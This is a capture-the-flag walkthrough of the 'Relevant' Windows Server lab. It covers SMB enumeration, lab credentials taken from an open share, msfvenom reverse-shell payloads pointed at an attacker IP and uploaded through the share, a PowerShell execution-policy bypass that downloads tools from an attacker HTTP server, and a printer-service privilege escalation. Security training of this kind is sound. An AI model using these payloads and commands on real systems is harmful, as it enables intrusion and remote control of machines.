<h1><font color="#FF69B4">Relevant</font></h1>

Penetration Testing Challenge

**You have been assigned to a client that wants a penetration test
conducted on an environment due to be released to production in seven
days. **

<h2><font color="#FF69B4"><u>Scope of Work</u></font></h2>

**The client requests that an engineer conducts an assessment of the
provided virtual environment. The client has asked that minimal
information be provided about the assessment, wanting the engagement
conducted from the eyes of a malicious actor (black box penetration
test).  The client has asked that you secure two flags (no location
provided) as proof of exploitation:**

- **User.txt**

- **Root.txt**

**Additionally, the client has provided the following scope
allowances:**

- **Any tools or techniques are permitted in this engagement, however we
  ask that you attempt manual exploitation first**

- **Locate and note all vulnerabilities found**

- **Submit the flags discovered to the dashboard**

- **Only the IP address assigned to your machine is in scope**

- **Find and report ALL vulnerabilities (yes, there is more than one
  path to root)**

**(Roleplay off)**

**I encourage you to approach this challenge as an actual penetration
test. Consider writing a report, to include an executive summary,
vulnerability and exploitation assessment, and remediation suggestions,
as this will benefit you in preparation for the eLearnSecurity Certified
Professional Penetration Tester or career as a penetration tester in the
field.**

**Note - Nothing in this room requires Metasploit**

**Machine may take up to 5 minutes for all services to start.**

Starting with numeration, I was given a specific scope so I will stick
to it (later I will conduct another test, but for now it’s enough).

Nmap -sCV IP_ADDRESS

Ports found:

1.  80 http

2.  135 msrpc

3.  139 netbios-ssn

4.  445 microsofft-ds

5.  3389 ms-wbt-server

More information, found rdp details:

1.  Domain name: Relevant

2.  Computer name: RELEVANT

<img src="./assets-relevant/image1.png"
style="width:6.26806in;height:4.31944in" />

Because I learned that this is a windows server (server 2016), there was
a need to find a way in to it’s system. I used this to gather
information:

enum4linux -P \<target-ip\>

Services I can use:

1.  Smb (most versions were available).

2.  No need for a username or password.

<img src="./assets-relevant/image2.png"
style="width:6.26806in;height:3.54028in" />

<img src="./assets-relevant/image3.png"
style="width:6.26806in;height:1.53125in" />

<img src="./assets-relevant/image4.png"
style="width:6.26806in;height:3.21181in" />

After learning this information, it was time to test the waters. I used
this to try and connect to the system, using a command to try and find
exposed shares:

smbclient -L //server_ip -U ‘’

smb://10.113.157.180/\<share-name\>

smbclient -L //\<server-ip\> -U ‘’

As can be seen, it took a few tries to get anything, but after a while i
did learn what I was suppose to do got the information I was looking
for:

<img src="./assets-relevant/image5.png"
style="width:6.26806in;height:1.85347in" />

<img src="./assets-relevant/image6.png"
style="width:6.26806in;height:2.53611in" />

smbclient -L //server -U ‘’

i tried connecting with of these exposed shares, but only the last one
worked: nt4wrksv

<img src="./assets-relevant/image7.png"
style="width:6.26806in;height:1.94792in" />

Then I got a smb connection to the system:

<img src="./assets-relevant/image8.png"
style="width:6.26806in;height:1.13472in" />

Inside this share I found a file with encoded (Base64) credentials, I
used Cyberchef to try and see what they were and got 2 users
credentials:

<img src="./assets-relevant/image9.png"
style="width:4.63606in;height:1.04181in" />

Bob - !P@\$\$WOrD!123

Bill - Juw4nnaM4n420696969!\$\$\$

To test these, I went back to enumeration, but they weren’t getting me
anything new. So I kept them but tried to find more information that
might help me.

enum4linux -u \<username\> -p \<password\> -a \<target-ip\>

rpcclient -U "" -N \<target-ip\>

rpcclient -U "domain/user%password" \<target-ip\>

Because these were getting me no where, I looked for a vulnerability
inside the server:

Nmap –script=vuln

I found that there was a v<span dir="rtl">ו</span>ln attached to a cve :
CVE-2017-0143

**<font color="#FF69B4">CVE-2017-0143</font>** is a critical Remote Code Execution (RCE)
vulnerability in Microsoft's **SMBv1** (Server Message Block version 1)
protocol—best known as one of the core vulnerabilities targeted by the
**EternalBlue** exploit (alongside **CVE-2017-0144**).

<img src="./assets-relevant/image10.png"
style="width:6.26806in;height:2.44097in" />

<img src="./assets-relevant/image11.png"
style="width:6.26806in;height:2.99792in" />

I looked for more information, and found the code in Exploit Db:

<img src="./assets-relevant/image12.png"
style="width:4.49021in;height:4.16725in" />

<img src="./assets-relevant/image13.png"
style="width:6.26806in;height:3.72986in" />

<img src="./assets-relevant/image14.png"
style="width:6.26806in;height:2.99028in" />

I won’t share the actual code, it’s very long but one of them simply
used a Metasploit command, so I figured I can just create what I need
with MSF venom:

I tried this first, but it didn’t work (I though it could be because it
was calling Metrpreter but it’s not. I simply used the wrong details) :

msfvenom -p windows/x64/meterpreter_reverse_tcp lhost=10.113.85.241
lport=5555 -f aspx -o shell.aspx

Then I tried a rev shell and i got a shell on the system:

The reason I needed shell, and that smb wasn’t enough, is that the smb
was connected to a specific share that I found. I needed more access to
find the flags, they weren’t there.

The way I opened the shell, was through putting the payload inside the
exposed share and starting the service using the url directed at that
file I added.

1.  Create the payload with msfvenom

    msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP
    LPORT=5555 -f aspx -o relevent.aspx

2.  Put the payload with the smb connection to shares nt4wrksv

3.  Opening the service using the url directly to the payload:

    http://LAB_IP:49663/nt4wrksv/relevent.aspx

Making the payload:

<img src="./assets-relevant/image15.png"
style="width:6.26806in;height:1.42708in" />

Adding the payload:

<img src="./assets-relevant/image16.png"
style="width:6.26806in;height:1.00347in" />

Now actually opening the shell was struggle, it took serval tries to get
it right.

Until I checked Nmap again to find the right port number to test, and
after trying all off them, only 49663 ave me the connection that I
needed.

<img src="./assets-relevant/image17.png"
style="width:6.26806in;height:2.71806in" />

As can be seen here, I had an open shell on iis apppool user, which in
this case gave me access to the user flag.

<img src="./assets-relevant/image18.png"
style="width:4.53188in;height:1.86484in" />

As can be seen here, a flag was found 😊

<img src="./assets-relevant/image19.png"
style="width:3.89638in;height:1.52105in" />

Now, I was trying to get the second flag, and it was a bit difficult.
There was a use named Administrator but I had no access to it, so what I
needed is a way to get priv esc to NT authority.

First try was to use Winpea but getting on to the system turned to be a
struggle. Until I learned about this bypass (Great for powershell not
being secure whatsoever):

For this there is a need to open an http server on the attacker’s
machine:

Python3 http.server 80

Powershell -ep bypass

Invoke-WebRequest [http://ip/file.exe -OutFile
file.exe](http://ip/file.exe%20-OutFile%20file.exe)

Invoke-WebRequest -u 'http://local-ip/file.exe' -o file.exe

This took some tries until I got it right and even after using it, I
didn’t et the priv esc that I was looking for.

<img src="./assets-relevant/image20.png"
style="width:5.328in;height:3.56656in" />

<img src="./assets-relevant/image21.png"
style="width:4.80275in;height:3.49007in" />

Even though I was able to get in to Administrator, which I couldn’t do
before, nothing was showing up for me. So, back to the drawing board.

<img src="./assets-relevant/image22.png"
style="width:5.70913in;height:3.2192in" />

Much like sudo -l I could try and see what I was able to do with the
privileges that I already got:

I found that this user is able temporarily assume a different user. So I
googled it and found that I can take advantage of a service on the
system, in this case a printer.

Getting this payload on to the system was also a struggle, there were a
lot off connection problem but I was able to put it inside the system.

<img src="./assets-relevant/image23.png"
style="width:6.26806in;height:2.52153in" />

Sa can be seen, the payload is there:

<img src="./assets-relevant/image24.png"
style="width:6.26806in;height:3.09028in" />

I was testing a few things to see what changed:

<img src="./assets-relevant/image25.png"
style="width:6.26806in;height:3.39931in" />

And after figuring out how to run this exploit, it worked and I got NT
authority:

<img src="./assets-relevant/image26.png"
style="width:5.55286in;height:2.34408in" />

As can be seen, a flag was found 😊

<img src="./assets-relevant/image27.png"
style="width:5.74038in;height:6.91763in" />

<h2><font color="#FF69B4">Important elements:</font></h2>

1.  Forbid access without identification.

2.  Remove and exposed credentials like I was able to find.

3.  Make sure no shares are open.

4.  Make sure a user can’t access services at an admin level.
